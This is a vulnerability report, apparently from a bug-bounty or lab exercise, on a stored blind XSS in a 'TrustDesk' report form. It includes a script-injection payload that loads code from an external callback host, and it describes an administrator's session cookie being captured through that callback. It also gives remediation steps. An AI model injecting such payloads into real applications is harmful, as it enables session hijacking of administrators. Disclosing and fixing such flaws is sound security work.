## Title
Blind XSS - TrustDesk Safety & Trust Center

## Description
A Stored Blind Cross-Site Scripting (XSS) vulnerability was discovered in the TrustDesk Safety & Trust Center reporting feature. Malicious input submitted through the report form is saved and later executes when an administrator accesses the submitted report. External callbacks received through XSS.Report confirm script execution within the administrative interface.

**Affected URL:** https://trustdesk.pwnedbox.site/report.php  
**Administrative URL:** https://trustdesk.pwnedbox.site/admin/view.php?id=2

## Steps to Reproduce
1. Navigate to the TrustDesk report submission page.
2. Insert the provided XSS payload into the report form fields.
3. Submit the report to save the supplied content.
4. Access the submitted report through the administrative dashboard.
5. Monitor the XSS.Report dashboard for callbacks triggered by the administrative page.

## POC (Proof of Concept)

**Target URL:** https://trustdesk.pwnedbox.site/report.php

**HTTP Method:** POST

**Affected Fields:** Report Title, Reported URL, Username/Profile, Description, Evidence/Context, and Reporter Name.

**Payload:**
```html
'"><script src=https://xss.report/c/hakama6969></script>
```

**Administrative URL:**
`https://trustdesk.pwnedbox.site/admin/view.php?id=2`

**Observed Result:**

The application accepted the submitted report and generated case number `TD-48B29739`. When the administrator opened the report, the injected JavaScript executed and generated callbacks on the XSS.Report dashboard.

The callback records provided the following evidence:
- **Execution Context:** The administrative report-view page.
- **Callback Source:** `trustdesk.pwnedbox.site`
- **Cookie Information:** The supplied evidence shows that PHP session-cookie information was received by the external callback service.
- **Report Reference:** `TD-48B29739`

This confirms that the injected script executed in the administrator's browser context and that session-cookie information was exposed through the callback.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/d8c10bce-730a-4143-89a6-2505f33a3d8a" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/5484d99f-8438-444c-bb8a-fa849e36aa9b" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/07315486-855e-4418-acc8-22bdd8e6a896" />

## Impact
An attacker could exploit this vulnerability by submitting a report containing malicious JavaScript that executes when an administrator reviews it.

Possible security consequences include:
- Exposure of administrator session-cookie information when accessible to JavaScript.
- Potential session hijacking if the captured cookie is valid and reusable.
- Unauthorized operations performed through the administrator's authenticated session.
- Exposure of sensitive information available within the administrative interface.
- Presentation of malicious or deceptive content to administrative users.

## Remediation
1. Implement context-aware output encoding for every user-controlled field before displaying report data.
2. Validate and sanitize submitted content using a trusted allowlist-based HTML sanitizer wherever HTML formatting is necessary.
3. Prevent untrusted values from being inserted directly into executable HTML, JavaScript, or DOM contexts.
4. Configure session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
5. Deploy a restrictive Content Security Policy (CSP) to help prevent unauthorized script execution.
6. Review administrator sessions potentially exposed through this vulnerability and invalidate affected sessions where necessary.
